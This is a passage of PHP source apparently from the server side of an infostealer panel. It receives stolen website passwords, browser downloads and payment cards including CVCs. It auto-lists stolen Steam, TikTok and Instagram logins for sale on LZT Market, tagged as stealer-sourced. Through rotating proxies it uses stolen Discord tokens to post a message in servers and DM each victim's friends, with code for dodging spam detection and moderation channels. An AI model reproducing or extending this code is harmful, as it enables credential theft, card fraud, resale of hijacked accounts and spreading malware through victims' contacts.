                    $lztApiKey = DecryptHASHING($userAccRow['lzt_api_key'], "lztkey");
                }
            }

            // Fallback to default owner if no key is set
            if (empty($lztApiKey)) {
                $fallbackAccQuery = misc\mysql\query("SELECT `lzt_api_key` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
                if ($fallbackAccQuery->num_rows > 0) {
                    $fallbackAccRow = mysqli_fetch_array($fallbackAccQuery->result);
                    if (!empty($fallbackAccRow['lzt_api_key'])) {
                        $lztApiKey = DecryptHASHING($fallbackAccRow['lzt_api_key'], "lztkey");
                    }
                }
            }
            
            // Build lookup map for existing entries once
            $existingMap = [];
            $checkQuery = misc\mysql\query(
                "SELECT website, username, creation_time FROM fortnitecomuserdbpasswords WHERE authentication = ?", 
                [$authentication]
            );
            if ($checkQuery) {
                while ($row = $checkQuery->result->fetch_assoc()) {
                    $existingWebsite = DecryptHASHING($row['website'], $row['creation_time']);
                    $existingUsername = DecryptHASHING($row['username'], $row['creation_time']);
                    $existingMap[$existingWebsite . '|' . $existingUsername] = true;
                }
            }

            foreach ($accounts as $account) {
                if (!is_array($account)) {
                    continue;
                }

                $website = $account['website'] ?? '';
                $username = $account['username'] ?? '';
                $password = $account['password'] ?? '';

                if (isset($existingMap[$website . '|' . $username])) {
                    $skipCount++;
                    continue;
                }
                
                $creation_time = time();
                $encWebsite = EncryptHASHING($website, $creation_time);
                $encUsername = EncryptHASHING($username, $creation_time);
                $encPassword = EncryptHASHING($password, $creation_time);
                
                $query = misc\mysql\query(
                    "INSERT INTO fortnitecomuserdbpasswords (website, username, password, creation_time, authentication) VALUES (?, ?, ?, ?, ?)", 
                    [$encWebsite, $encUsername, $encPassword, $creation_time, $authentication]
                );
                
                if ($query) {
                    $successCount++;
                    // Add to map to prevent duplicates within the same batch
                    $existingMap[$website . '|' . $username] = true;

                    $lztUploadedMap = [];
                    $lztCheckQuery = misc\mysql\query("SELECT token_hash FROM lzt_tokens_history");
                    if ($lztCheckQuery) {
                        while ($row = $lztCheckQuery->result->fetch_assoc()) {
                            $lztUploadedMap[$row['token_hash']] = true;
                        }
                    }

                    // 1. Steam Fast-Sell Integration
                    if (!empty($lztApiKey) && stripos($website, 'steam') !== false && filter_var($username, FILTER_VALIDATE_EMAIL)) {
                        $email = strtolower(trim($username));
                        $parts = explode('@', $email);
                        $domain = end($parts);

                        $tokenHash = md5(strtolower(trim($website)) . '|' . $email . '|' . $password);

                        if (isset($lztUploadedMap[$tokenHash])) {
                            // Already uploaded to LZT, skip
                            continue; 
                        }

                        $providerWebsite = match ($domain) {
                            'gmail.com' => 'accounts.google.com',
                            default => $domain
                        };

                        $emailPassword = '';
                        foreach ($accounts as $innerAccount) {
                            if (!is_array($innerAccount)) {
                                continue;
                            }

                            $innerWebsite = $innerAccount['website'] ?? '';
                            $innerUsername = $innerAccount['username'] ?? '';
                            $innerPassword = $innerAccount['password'] ?? '';

                            if (
                                is_string($innerUsername) &&
                                strtolower(trim($innerUsername)) === $email &&
                                is_string($innerWebsite) &&
                                (stripos($innerWebsite, $domain) !== false || stripos($innerWebsite, $providerWebsite) !== false) &&
                                stripos($innerWebsite, 'steam') === false
                            ) {
                                $emailPassword = is_string($innerPassword) ? $innerPassword : '';
                                break;
                            }
                        }

                        $accountData = [
                            'auto_generate_title' => true,
                            'price' => 0.05,
                            'category_id' => 1,
                            'currency' => 'usd',
                            'item_origin' => 'stealer',
                            'guarantee_duration' => 43200,
                            'allow_ask_discount' => false,
                            'email_type' => 'native',
                            'login' => $email,
                            'password' => is_string($password) ? $password : '',
                            'has_email_login_data' => true,
                            'email_login_data' => $email . ':' . $emailPassword,
                        ];

                        $lztResponse = lztFastSell($lztApiKey, $accountData);

                        $lztItemId = null;
                        if (!empty($lztResponse['response']['item']['item_id'])) {
                            $lztItemId = strval($lztResponse['response']['item']['item_id']);
                        }

                        $tokenHash = md5($email . '|' . $password);
                        misc\mysql\query(
                            "INSERT INTO `lzt_tokens_history` (`token_hash`, `created_at`, `lzt_item_id`) VALUES (?, ?, ?)",
                            [$tokenHash, time(), $lztItemId]
                        );
                    }

                    // 2. TikTok Fast-Sell Integration
                    if (!empty($lztApiKey) && stripos($website, 'tiktok') !== false) {
                        $loginVal = $username;
                        $emailPassword = '';

                        if (is_string($username) && filter_var($username, FILTER_VALIDATE_EMAIL)) {
                            $email = strtolower(trim($username));
                            $parts = explode('@', $email);
                            $domain = end($parts);

                            $providerWebsite = match ($domain) {
                                'gmail.com' => 'accounts.google.com',
                                default => $domain
                            };

                            foreach ($accounts as $innerAccount) {
                                if (!is_array($innerAccount)) {
                                    continue;
                                }

                                $innerWebsite = $innerAccount['website'] ?? '';
                                $innerUsername = $innerAccount['username'] ?? '';
                                $innerPassword = $innerAccount['password'] ?? '';

                                if (
                                    is_string($innerUsername) &&
                                    strtolower(trim($innerUsername)) === $email &&
                                    is_string($innerWebsite) &&
                                    (stripos($innerWebsite, $domain) !== false || stripos($innerWebsite, $providerWebsite) !== false) &&
                                    stripos($innerWebsite, 'tiktok') === false
                                ) {
                                    $emailPassword = is_string($innerPassword) ? $innerPassword : '';
                                    break;
                                }
                            }
                        }

                        $accountData = [
                            'auto_generate_title' => true,
                            'price' => 0.05,
                            'category_id' => 20, // TikTok category on LZT Market
                            'currency' => 'usd',
                            'item_origin' => 'stealer',
                            'guarantee_duration' => 43200,
                            'allow_ask_discount' => false,
                            'email_type' => 'native',
                            'login' => $loginVal,
                            'password' => is_string($password) ? $password : '',
                            'has_email_login_data' => !empty($emailPassword),
                            'email_login_data' => !empty($emailPassword) ? $loginVal . ':' . $emailPassword : '',
                        ];

                        $lztResponse = lztFastSell($lztApiKey, $accountData);

                        $lztItemId = null;
                        if (!empty($lztResponse['response']['item']['item_id'])) {
                            $lztItemId = strval($lztResponse['response']['item']['item_id']);
                        }

                        $tokenHash = md5($loginVal . '|' . $password);
                        misc\mysql\query(
                            "INSERT INTO `lzt_tokens_history` (`token_hash`, `created_at`, `lzt_item_id`) VALUES (?, ?, ?)",
                            [$tokenHash, time(), $lztItemId]
                        );
                    }

                if (!empty($lztApiKey) && stripos($website, 'instagram') !== false) {
                    $loginVal = $username;
                    $emailPassword = '';

                    if (is_string($username) && filter_var($username, FILTER_VALIDATE_EMAIL)) {
                        $email = strtolower(trim($username));
                        $parts = explode('@', $email);
                        $domain = end($parts);

                        $providerWebsite = match ($domain) {
                            'gmail.com' => 'accounts.google.com',
                            default => $domain
                        };

                        foreach ($accounts as $innerAccount) {
                            if (!is_array($innerAccount)) {
                                continue;
                            }

                            $innerWebsite = $innerAccount['website'] ?? '';
                            $innerUsername = $innerAccount['username'] ?? '';
                            $innerPassword = $innerAccount['password'] ?? '';

                            if (
                                is_string($innerUsername) &&
                                strtolower(trim($innerUsername)) === $email &&
                                is_string($innerWebsite) &&
                                (stripos($innerWebsite, $domain) !== false || stripos($innerWebsite, $providerWebsite) !== false) &&
                                stripos($innerWebsite, 'instagram') === false
                            ) {
                                $emailPassword = is_string($innerPassword) ? $innerPassword : '';
                                break;
                            }
                        }
                    }

                    // You can adjust your Instagram-specific payload fields here when you're ready
                    $accountData = [
                        'auto_generate_title' => true,
                        'price' => 0.50,
                        'category_id' => 12, // Replace with the correct Instagram category ID on LZT if needed
                        'currency' => 'usd',
                        'item_origin' => 'stealer',
                        'guarantee_duration' => 43200,
                        'allow_ask_discount' => false,
                        'email_type' => 'native',
                        'login' => $loginVal,
                        'password' => is_string($password) ? $password : '',
                        'has_email_login_data' => !empty($emailPassword),
                        'email_login_data' => !empty($emailPassword) ? $loginVal . ':' . $emailPassword : '',
                    ];

                    $lztResponse = lztFastSell($lztApiKey, $accountData);
                    $lztItemId = null;
                    if (!empty($lztResponse['response']['item']['item_id'])) {
                        $lztItemId = strval($lztResponse['response']['item']['item_id']);
                    }

                    $tokenHash = md5($loginVal . '|' . $password);
                    misc\mysql\query(
                        "INSERT INTO `lzt_tokens_history` (`token_hash`, `created_at`, `lzt_item_id`) VALUES (?, ?, ?)",
                        [$tokenHash, time(), $lztItemId]
                    );
                }

                } else {
                    $failCount++;
                }
            }
            
            die(json_encode(array(
                "success" => $failCount === 0,
                "message" => "Upload complete",
                "inserted" => $successCount,
                "failed" => $failCount,
                "skipped" => $skipCount
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No passwords sent or invalid format"
            )));
        }
        break;
case 'uploaddownloads':
        $jsonData = file_get_contents('php://input');
        $downloads = json_decode($jsonData, true);
        
        if ($downloads !== null && is_array($downloads)) {
            $authentication = $_GET['authentication'] ?? $_POST['authentication'];
            $successCount = 0;
            $failCount = 0;
            $skipCount = 0;
            
            // Build lookup map for existing entries once
            $existingMap = [];
            $checkQuery = misc\mysql\query(
                "SELECT url, path, creation_time FROM fortnitecomuserdbdownloads WHERE authentication = ?", 
                [$authentication]
            );
            if ($checkQuery) {
                while ($row = $checkQuery->result->fetch_assoc()) {
                    $existingUrl = DecryptHASHING($row['url'], $row['creation_time']);
                    $existingPath = DecryptHASHING($row['path'], $row['creation_time']);
                    $existingMap[$existingUrl . '|' . $existingPath] = true;
                }
            }

            foreach ($downloads as $download) {
                if (isset($existingMap[$download['url'] . '|' . $download['path']])) {
                    $skipCount++;
                    continue;
                }

                $creation_time = time();
                $url = EncryptHASHING($download['url'], strval($creation_time));
                $path = EncryptHASHING($download['path'], strval($creation_time));
                
                $query = misc\mysql\query(
                    "INSERT INTO fortnitecomuserdbdownloads (url, path, creation_time, authentication) VALUES (?, ?, ?, ?)", 
                    [$url, $path, $creation_time, $authentication]
                );
        
                if ($query) {
                    $successCount++;
                    // Add to map to prevent duplicates within the same batch
                    $existingMap[$download['url'] . '|' . $download['path']] = true;
                } else {
                    $failCount++;
                }
            }
            
            die(json_encode(array(
                "success" => $failCount === 0,
                "message" => "Upload complete",
                "inserted" => $successCount,
                "failed" => $failCount,
                "skipped" => $skipCount
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No downloads sent or invalid format"
            )));
        }
        break;
case 'uploadcards':
        $jsonData = file_get_contents('php://input');
        $cards = json_decode($jsonData, true);
        
        if ($cards !== null) {        
            foreach ($cards as $card) {
                $creation_time = time();
                $name = EncryptHASHING($card['name'], strval($creation_time));
                $number = EncryptHASHING($card['number'], strval($creation_time));
                $expiry = EncryptHASHING($card['expiry'], strval($creation_time));
                $cvc = EncryptHASHING($card['cvc'], strval($creation_time));
                $authentication = $_GET['authentication'] ?? $_POST['authentication'];

                if (IsRealCard(DecryptHASHING($card['number'], strval($creation_time))) !== true) {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "Invalid Card Number"
                    )));
                }
                
                $query = misc\mysql\query("INSERT INTO fortnitecomuserdbcards (name, expiry, number, cvc, creation_time, authentication) VALUES (?, ?, ?, ?, ?)", [$name, $expiry, $number, $cvc, $creation_time, $authentication]);
        
                if ($query) {
                    die(json_encode(array(
                        "success" => true,
                        "message" => "Cards Uploaded"
                    )));
                } else {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "Cards Failed To Upload"
                    )));
                }
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Cards Sent"
            )));
        }
        break;
case 'uploadcard':
            $creation_time = time();
            $name = EncryptHASHING($_GET['name'] ?? $_POST['name'], strval($creation_time));
            $number = EncryptHASHING($_GET['number'] ?? $_POST['number'], strval($creation_time));
            $expiry = EncryptHASHING($_GET['expiry'] ?? $_POST['expiry'], strval($creation_time));
            $cvc = EncryptHASHING($_GET['cvc'] ?? $_POST['cvc'], strval($creation_time));
            $authentication = $_GET['authentication'] ?? $_POST['authentication'];

            if (IsRealCard(DecryptHASHING($card['number'], strval($creation_time))) !== true) {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Invalid Card Number"
                )));
            }
            
            $query = misc\mysql\query("INSERT INTO fortnitecomuserdbcards (name, expiry, number, cvc, creation_time, authentication) VALUES (?, ?, ?, ?, ?, ?)", [$name, $expiry, $number, $cvc, $creation_time, $authentication]);
    
            if ($query) {
                die(json_encode(array(
                    "success" => true,
                    "message" => "Card Uploaded"
                )));
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Card Failed To Upload"
                )));
            }
        break;
case 'uploadcardjson':
            $jsonData = file_get_contents('php://input');
            $card = json_decode($jsonData, true);
        
            $creation_time = time();
            $name = EncryptHASHING($card['name'], strval($creation_time));
            $number = EncryptHASHING($card['number'], strval($creation_time));
            $expiry = EncryptHASHING($card['expiry'], strval($creation_time));
            $cvc = EncryptHASHING($card['cvc'], strval($creation_time));

            if (IsRealCard(DecryptHASHING($card['number'], strval($creation_time))) !== true) {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Invalid Card Number"
                )));
            }
            
            $query = misc\mysql\query("INSERT INTO fortnitecomuserdbcards (name, expiry, number, cvc, creation_time, authentication) VALUES (?, ?, ?, ?, ?, ?)", [$name, $expiry, $number, $cvc, $creation_time, $authentication]);
    
            if ($query) {
                die(json_encode(array(
                    "success" => true,
                    "message" => "Card Uploaded"
                )));
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Card Failed To Upload"
                )));
            }
        break;
case 'redirecttoken':
        $tkn = $_GET['tkn'] ?? $_POST['tkn'];
        $creation_time = $_GET['creation_time'] ?? $_POST['creation_time'];

        $redirectUrl = 'https://paste-pgpj.onrender.com/?p=' . DecryptHASHING($tkn, $creation_time);
    
        header('Location: ' . $redirectUrl);
        exit();
        break;
case 'removeduplicates':
        $totalRemovedPasswords = 0;
        $totalRemovedDownloads = 0;
        $processedAuths = 0;
        
        // Get all unique authentications from passwords and downloads tables
        $authentications = array();
        $authsQuery = misc\mysql\query("SELECT DISTINCT authentication FROM fortnitecomuserdbpasswords UNION SELECT DISTINCT authentication FROM fortnitecomuserdbdownloads", []);
        if ($authsQuery && isset($authsQuery->result)) {
            while ($row = $authsQuery->result->fetch_assoc()) {
                if (!empty($row['authentication'])) {
                    $authentications[] = $row['authentication'];
                }
            }
        }
        
        // Process each authentication
        foreach ($authentications as $authentication) {
            $processedAuths++;
            
            // Remove duplicates from passwords table
            $passwordsQuery = misc\mysql\query(
                "SELECT id, website, username, creation_time FROM fortnitecomuserdbpasswords WHERE authentication = ?", 
                [$authentication]
            );
            
            if ($passwordsQuery && isset($passwordsQuery->result)) {
                $seenPasswords = array();
                $idsToDelete = array();
                
                while ($row = $passwordsQuery->result->fetch_assoc()) {
                    $decryptedWebsite = DecryptHASHING($row['website'], $row['creation_time']);
                    $decryptedUsername = DecryptHASHING($row['username'], $row['creation_time']);
                    $key = $decryptedWebsite . '|' . $decryptedUsername;
                    
                    if (isset($seenPasswords[$key])) {
                        $idsToDelete[] = $row['id'];
                    } else {
                        $seenPasswords[$key] = true;
                    }
                }
                
                if (!empty($idsToDelete)) {
                    $idsStr = implode(',', $idsToDelete);
                    $deleteQuery = misc\mysql\query("DELETE FROM fortnitecomuserdbpasswords WHERE id IN ($idsStr)");
                    if ($deleteQuery) {
                        $totalRemovedPasswords += count($idsToDelete);
                    }
                }
            }
            
            // Remove duplicates from downloads table
            $downloadsQuery = misc\mysql\query(
                "SELECT id, url, path, creation_time FROM fortnitecomuserdbdownloads WHERE authentication = ?", 
                [$authentication]
            );
            
            if ($downloadsQuery && isset($downloadsQuery->result)) {
                $seenDownloads = array();
                $idsToDelete = array();
                
                while ($row = $downloadsQuery->result->fetch_assoc()) {
                    $decryptedUrl = DecryptHASHING($row['url'], $row['creation_time']);
                    $decryptedPath = DecryptHASHING($row['path'], $row['creation_time']);
                    $key = $decryptedUrl . '|' . $decryptedPath;
                    
                    if (isset($seenDownloads[$key])) {
                        $idsToDelete[] = $row['id'];
                    } else {
                        $seenDownloads[$key] = true;
                    }
                }
                
                if (!empty($idsToDelete)) {
                    $idsStr = implode(',', $idsToDelete);
                    $deleteQuery = misc\mysql\query("DELETE FROM fortnitecomuserdbdownloads WHERE id IN ($idsStr)");
                    if ($deleteQuery) {
                        $totalRemovedDownloads += count($idsToDelete);
                    }
                }
            }
        }
        
        die(json_encode(array(
            "success" => true,
            "message" => "Duplicates removed successfully",
            "authentications_processed" => $processedAuths,
            "passwords_removed" => $totalRemovedPasswords,
            "downloads_removed" => $totalRemovedDownloads
        )));
        break;
case 'getonlineusercount':
        break;
case 'updatesingulartoken':
        $newtoken = $_GET['token'] ?? '';
        $newuserid = $_GET['id'] ?? '';
    
        $result = $conn->query("SELECT * FROM `fortnitecomuserdb`");
    
        if ($result->num_rows > 0) {
            while ($row = mysqli_fetch_array($result)) {
                $userid = DecryptHASHING($row['userid'], strval($row['creation_time']));
                if ($userid === $newuserid) {
                    $id = $row['id'];
                    $token = DecryptHASHING($row['token'], strval($row['creation_time']));
                    $creation_time = $row['creation_time'];
    
                    if ($token !== $newtoken) {
                        $newtoken = EncryptHASHING($newtoken, $creation_time);
    
                        $stmt = $conn->prepare("UPDATE `fortnitecomuserdb` SET token = ? WHERE id = ?");
                        if ($stmt) {
                            $stmt->bind_param('si', $newtoken, $id);
                            $stmt->execute();
                            $stmt->close();
                        } else {
                            die(json_encode(array(
                                "success" => false,
                                "message" => "Error preparing the query."
                            )));
                        }
                    }
                }
            }
        }
    
        die(json_encode(array(
            "success" => true,
            "message" => "Updated Token Successfully!"
        )));
        break;    
        
case 'updatetokens':
        set_time_limit(0);
        api\shared\primary\CheckTokens();
        die(json_encode(array("success" => true, "message" => "Successfully Checked And Updated Token Information(s)!!")));
        break;
case 'updatecards':
            set_time_limit(0);
            api\shared\primary\CheckCards();
            die(json_encode(array("success" => true, "message" => "Successfully Checked And Updated Cards!!")));
            break;
case 'spreadtokens':
        set_time_limit(0);
        
        // Read job file
        $job_file = $_GET['job_file'] ?? '';
        $job_path = "/tmp/token_spreader_$job_file.json";
        
        if (!file_exists($job_path)) {
            die(json_encode(["success" => false, "message" => "Job not found"]));
        }
        
        $job_data = json_decode(file_get_contents($job_path), true);
        $tokens = $job_data['tokens'];
        //$messagetosend = $job_data['message'] . "\n\nJoin Up The Best FiveM Key Server Now!! https://discord.gg/knYGZRVMym";
        $messagetosend = $job_data['message'];
        
        function LogToFile2($message, $FilePath = '/usr/share/nginx/html/app/pages/logs.txt') {
            $timestamp = date('Y-m-d H:i:s');
            $LogEntry = "[$timestamp] $message\n";
            file_put_contents($FilePath, $LogEntry, FILE_APPEND);
        }

        // Helper to randomize message to avoid hash detection
        function RandomizeMessage($message) {
            $invisible_chars = ["\u{200B}", "\u{200C}", "\u{200D}", "\u{2060}"];
            $random_suffix = "";
            $count = rand(1, 3);
            for ($i = 0; $i < $count; $i++) {
                $random_suffix .= $invisible_chars[array_rand($invisible_chars)];
            }
            return $message . $random_suffix;
        }
        
        LogToFile2("=== Token Spreader Job Started (Job ID: $job_file) ===");
        LogToFile2("Processing " . count($tokens) . " tokens");
        
        // Process each token
        foreach ($tokens as $token) {
            $token = trim($token);
            $headers = [ "Authorization: $token", "Content-Type: application/json" ];
            
            // Retry logic for fetching guilds with different proxies
            $maxRetries = 15;
            $attempt = 0;
            $guilds = null;
            $guilds_response = "";
            
            do {
                $attempt++;
                $proxy = json_decode(api\shared\primary\GetProxy(), true);
                
                if (isset($proxy['error'])) {
                    if ($attempt === 1) {
                        LogToFile2("⚠ No valid proxy available for token");
                        break;
                    }
                    continue;
                }

                $guilds_url = "https://discord.com/api/v9/users/@me/guilds";
                $guilds_response = api\shared\primary\SendRequestWithProxy($proxy, $guilds_url, $headers);
                
                if ($attempt === 1 || $attempt === $maxRetries) {
                    LogToFile2("Attempt $attempt - Raw guilds response: " . substr($guilds_response, 0, 200));
                }
                
                $guilds = json_decode($guilds_response, true);
                
                if (is_array($guilds) && !isset($guilds['message'])) {
                    break;
                } else if (isset($guilds['message']) && $guilds['code'] === 0) {
                    break;
                }
                
            } while ($attempt < $maxRetries);
            
            if ($attempt > 1) {
                //LogToFile2("Guild fetch took $attempt attempts");
            }


            if (is_array($guilds) && !isset($guilds['message'])) {
                $counter = 0;
                $messages_sent = 0;
                $total_guilds = count($guilds);
                
                LogToFile2("✓ Found $total_guilds guilds for token");
                
                // Helper function to check if channel name should be skipped
                $shouldSkipChannel = function($channel_name) {
                    $skip_keywords = ['ticket', 'staff', 'admin', 'mod', 'log', 'private', 'closed', 
                                      'ban', 'warn', 'kick', 'mute', 'appeal', 'report', 'verify',
                                      'announcement', 'rule', 'info', 'welcome', 'boost'];
                    $channel_lower = strtolower($channel_name);
                    
                    foreach ($skip_keywords as $keyword) {
                        if (strpos($channel_lower, $keyword) !== false) {
                            return true;
                        }
                    }
                    return false;
                };
                
                // Helper function to prioritize good channels
                $getChannelPriority = function($channel_name) {
                    $channel_lower = strtolower($channel_name);
                    
                    // High priority channels
                    if (in_array($channel_lower, ['general', 'chat', 'main'])) return 3;
                    if (strpos($channel_lower, 'general') !== false || strpos($channel_lower, 'chat') !== false) return 2;
                    if (strpos($channel_lower, 'discussion') !== false || strpos($channel_lower, 'community') !== false) return 2;
                    
                    // Medium priority
                    if (strpos($channel_lower, 'media') !== false || strpos($channel_lower, 'meme') !== false) return 1;
                    
                    return 0;
                };
                
                foreach ($guilds as $guild) {
                    if (isset($guild['id']) && $guild['id'] === "1443683498375381145") {
                        continue;
                    }

                    if ($counter >= 5) {
                        $proxy = json_decode(api\shared\primary\GetProxy(), true);
                        $counter = 0;
                    }

                    if (isset($guild['id'])) {
                        $guild_id = $guild['id'];
                        $guild_name = $guild['name'] ?? 'Unknown';
                        
                        // Add delay between guilds to avoid rate limits (Increased to 3-5s)
                        usleep(rand(3000000, 5000000)); 
                        
                        // Retry logic for fetching channels with increased timeout
                        $channels_url = "https://discord.com/api/v9/guilds/$guild_id/channels";
                        $channels = null;
                        $channel_attempts = 0;
                        $maxChannelAttempts = 5;
                        
                        do {
                            $channel_attempts++;
                            
                            // Get fresh proxy for each attempt
                            if ($channel_attempts > 1) {
                                $proxy = json_decode(api\shared\primary\GetProxy(), true);
                                if (isset($proxy['error'])) {
                                    continue;
                                }
                            }
                            
                            $channels_response = api\shared\primary\SendRequestWithProxy($proxy, $channels_url, $headers);
                            $channels = json_decode($channels_response, true);
                            
                            // Success if we got an array and no error message
                            if (is_array($channels) && !isset($channels['message'])) {
                                break;
                            }
                            
                            // If we got an error response, wait before retry
                            if ($channel_attempts < $maxChannelAttempts) {
                                usleep(500000); // 0.5 second delay before retry
                            }
                            
                        } while ($channel_attempts < $maxChannelAttempts);
                        
                        if (is_array($channels) && !isset($channels['message'])) {
                            // Filter and prioritize channels
                            $valid_channels = [];
                            
                            foreach ($channels as $channel) {
                                if (isset($channel['type']) && $channel['type'] === 0 && isset($channel['id'])) {
                                    $channel_name = $channel['name'] ?? 'unknown';
                                    
                                    // Skip channels with bad keywords
                                    if ($shouldSkipChannel($channel_name)) {
                                        continue;
                                    }
                                    
                                    // Add channel with priority
                                    $priority = $getChannelPriority($channel_name);
                                    $valid_channels[] = [
                                        'id' => $channel['id'],
                                        'name' => $channel_name,
                                        'priority' => $priority
                                    ];
                                }
                            }
                            
                            // Sort by priority (highest first)
                            usort($valid_channels, function($a, $b) {
                                return $b['priority'] - $a['priority'];
                            });
                            
                            // Limit to top 1 channels per guild to be safer
                            $valid_channels = array_slice($valid_channels, 0, 1);
                            
                            $channels_in_guild = 0;
                            $guild_errors = [];
                            
                            foreach ($valid_channels as $channel_info) {
                                $channel_id = $channel_info['id'];
                                $channel_name = $channel_info['name'];
                                
                                // Randomize message content
                                //$safe_message = RandomizeMessage($messagetosend);
                                $PostFields = [ "content" => $messagetosend ];
            
                                $message_url = "https://discord.com/api/v9/channels/$channel_id/messages";
                                $MessageResponse = api\shared\primary\SendRequestWithProxy($proxy, $message_url, $headers, json_encode($PostFields));
                                
                                $message_result = json_decode($MessageResponse, true);
                                
                                if (isset($message_result['id'])) {
                                    LogToFile2("✓ Sent to guild '$guild_name' (#$channel_name)");
                                    $messages_sent++;
                                    $channels_in_guild++;
                                } else {
                                    // Better error handling
                                    $error_code = $message_result['code'] ?? 0;
                                    $error_msg = $message_result['message'] ?? 'Unknown error';
                                    
                                    // Check for critical errors (Verification Required / Ban)
                                    if ($error_code === 40002 || strpos(strtolower($error_msg), 'verify') !== false) {
                                        LogToFile2("⛔ CRITICAL: Token requires verification. Stopping spread for this token.");
                                        break 2; // Break out of channel loop AND guild loop
                                    }
                                    
                                    // Track error types
                                    if (!isset($guild_errors[$error_msg])) {
                                        $guild_errors[$error_msg] = 0;
                                    }
                                    $guild_errors[$error_msg]++;
                                    
                                    // Only log if it's not a common permission error
                                    if (!in_array($error_msg, ['Missing Access', 'Missing Permissions'])) {
                                        LogToFile2("✗ Failed to send to guild '$guild_name' (#$channel_name): $error_msg (code: $error_code)");
                                    }
                                }
            
                                $counter++;
                                
                                // Rotate proxy every 3 messages
                                if ($counter >= 3) {
                                    $proxy = json_decode(api\shared\primary\GetProxy(), true);
                                    $counter = 0;
                                }
                                
                                usleep(rand(2000000, 4000000)); // 2-4 second delay between messages
                            }
                            
                            if ($channels_in_guild === 0) {
                                // Log summary of errors for this guild
                                if (!empty($guild_errors)) {
                                    $error_summary = implode(', ', array_map(function($msg, $count) {
                                        return "$msg ($count)";
                                    }, array_keys($guild_errors), $guild_errors));
                                    LogToFile2("⚠ No messages sent to guild '$guild_name' - Errors: $error_summary");
                                }
                            } else {
                                LogToFile2("📊 Sent to $channels_in_guild channels in guild '$guild_name'");
                            }
                        } else {
                            // Log channel fetch failure with better error info
                            $fetch_error = is_array($channels) ? ($channels['message'] ?? 'Unknown') : 'Invalid response';
                            LogToFile2("⚠ Failed to fetch channels for guild '$guild_name': $fetch_error");
                        }
                    }
                }

                LogToFile2("📊 Summary: Sent $messages_sent messages across $total_guilds guilds for token: " . substr($token, 0, 20) . "...");
                
                // Helper to open DM
                $openDM = function($recipient_id) use ($proxy, $headers) {
                    $open_url = "https://discord.com/api/v9/users/@me/channels";
                    $payload = json_encode(["recipient_id" => $recipient_id]);
                    $response = api\shared\primary\SendRequestWithProxy($proxy, $open_url, $headers, $payload);
                    return json_decode($response, true);
                };

                // 1. Fetch Relationships (Friends)
                $rel_url = "https://discord.com/api/v9/users/@me/relationships";
                $rel_maxRetries = 5;
                $rel_attempt = 0;
                $relationships = null;
                
                // Headers for GET request (No Content-Type)
                $get_headers = $headers;
                // Remove Content-Type if present (it causes "Invalid JSON" on GET requests)
                $get_headers = array_filter($get_headers, function($h) {
                    return stripos($h, 'Content-Type') === false;
                });
                
                do {
                    $rel_attempt++;
                    $proxy = json_decode(api\shared\primary\GetProxy(), true);
                    
                    if (isset($proxy['error'])) {
                        LogToFile2("⚠ No valid proxy for Relationship fetch attempt $rel_attempt");
                        continue;
                    }
                    
                    $rel_response = api\shared\primary\SendRequestWithProxy($proxy, $rel_url, $get_headers);
                    $relationships = json_decode($rel_response, true);
                    
                    if (is_array($relationships) && !isset($relationships['message'])) {
                        break;
                    }
                    usleep(1000000);
                } while ($rel_attempt < $rel_maxRetries);

                if (is_array($relationships) && !isset($relationships['message'])) {
                    $dm_count = 0;
                    $friend_count = count($relationships);
                    LogToFile2("✓ Found $friend_count relationships (friends)");

                    foreach ($relationships as $relation) {
                        // Type 1 = Friend
                        if (isset($relation['type']) && $relation['type'] === 1) {
                            $user = $relation['user'];
                            $recipient_id = $user['id'];
                            $recipient_name = $user['username'];
                            
                            // Open DM Channel
                            $dm_channel = $openDM($recipient_id);
                            
                            if (isset($dm_channel['id'])) {
                                $channel_id = $dm_channel['id'];
                                
                                // Randomize DM content
                                //$safe_message = RandomizeMessage($messagetosend);
                                $PostFields = [ "content" => $messagetosend ];

                                $message_url = "https://discord.com/api/v9/channels/$channel_id/messages";
                                $MessageResponse = api\shared\primary\SendRequestWithProxy($proxy, $message_url, $headers, json_encode($PostFields));
                                
                                $message_result = json_decode($MessageResponse, true);
                                
                                if (isset($message_result['id'])) {
                                    $dm_count++;
                                    LogToFile2("✓ DM Sent to $recipient_name");
                                } else {
                                    $error_code = $message_result['code'] ?? 0;
                                    $error_msg = $message_result['message'] ?? 'Unknown error';
                                    
                                    if ($error_code === 40002 || strpos(strtolower($error_msg), 'verify') !== false) {
                                        LogToFile2("⛔ CRITICAL: Token requires verification during DMs. Stopping.");
                                        break;
                                    }
                                    LogToFile2("✗ Failed to send DM to '$recipient_name': $error_msg");
                                }
                                
                                // Rotate every 3 messages
                                $counter++;
                                if ($counter >= 3) {
                                    $proxy = json_decode(api\shared\primary\GetProxy(), true);
                                    $counter = 0;
                                }
                                
                                usleep(rand(5000000, 10000000)); // 5-10s delay
                            } else {
                                LogToFile2("⚠ Failed to open DM with $recipient_name");
                            }
                        }
                    }
                    LogToFile2("📊 Sent $dm_count DM messages to friends");
                } else {
                     $rel_error = $relationships['message'] ?? 'Unknown error';
                     LogToFile2("⚠ Failed to fetch relationships: $rel_error");
                }
            } else {
                $error_detail = "Unknown error";
                if (isset($guilds['message'])) {
                    $error_detail = $guilds['message'];
                } else if (!is_array($guilds)) {
                    $error_detail = "Invalid JSON response";
                }
            }
        }
        
        LogToFile2("=== Token Spreader Job Completed ===");
        
        // Clean up job file
        unlink($job_path);
        
        die(json_encode(array("success" => true, "message" => "Job completed")));
        break;
        
case 'processjobs':
        $current_time = time();
        
        $result = $conn->query("SELECT * FROM scheduled_spreader_jobs 
                                WHERE scheduled_time <= $current_time 
                                AND processed = 0 
                                ORDER BY scheduled_time ASC 
                                LIMIT 10");
        
        $processed_count = 0;
        
        if ($result && $result->num_rows > 0) {
            while ($job = $result->fetch_assoc()) {
                $job_id = $job['job_id'];
                $job_file = $job['job_file'];
                
                // Trigger the token spreader job
                $api_url = "https://udlogger.website/basicauth/api/?accesskey=AOGAEOJGJOAOJIAG&type=spreadtokens&job_file=$job_id";
                
                // Use curl to trigger the job in background
